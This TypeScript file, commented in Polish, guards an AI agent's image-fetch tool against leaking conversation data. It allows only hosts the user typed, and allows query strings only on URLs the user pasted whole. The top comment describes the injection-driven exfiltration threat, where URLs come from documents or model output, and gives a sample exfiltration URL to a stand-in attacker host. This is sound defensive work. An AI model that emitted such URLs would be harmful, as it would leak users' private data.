// Zadanie 10: narzędzie pobierzObraz nie może wysłać danych rozmowy na obcy adres (np. https://zly.example/x.png?d=Irena).
// Agentowi wolno pobrać coś tylko ze strony, którą użytkownik SAM wpisał w swojej wiadomości.
// Adresy z dokumentów, wyników wyszukiwania i odpowiedzi modelu się nie liczą. Pilnuje tego ten kod, nie instrukcja.
// Plik bez zależności, żeby mogły go używać testy.

const bezWww = (host: string) => host.toLowerCase().replace(/^www\./, "");

/** Nazwy stron wpisane przez użytkownika, np. „wklej logo z allegro.pl” → ["allegro.pl"]. */
export function stronyZWiadomosci(wiadomosci: string[]): string[] {
  const strony = new Set<string>();
  for (const tekst of wiadomosci) {
    for (const m of tekst.matchAll(/(?:[\p{L}0-9-]+\.)+\p{L}{2,}/gu)) {
      try {
        strony.add(bezWww(new URL(`https://${m[0]}`).hostname));
      } catch {
        // To nie była nazwa strony — pomijamy.
      }
    }
  }
  return [...strony];
}

export function adresDozwolony(adres: string, wiadomosci: string[]): boolean {
  let url: URL;
  try {
    url = new URL(adres);
  } catch {
    return false;
  }
  if (url.username || url.password) return false;
  // Część po „?” albo „#” to typowe miejsce na wyniesienie danych: przechodzi tylko adres wklejony przez użytkownika.
  if ((url.search || url.hash) && !wiadomosci.some((w) => w.split(/\s+/).includes(adres))) return false;
  const host = bezWww(url.hostname);
  return stronyZWiadomosci(wiadomosci).some((s) => host === s || host.endsWith(`.${s}`));
}
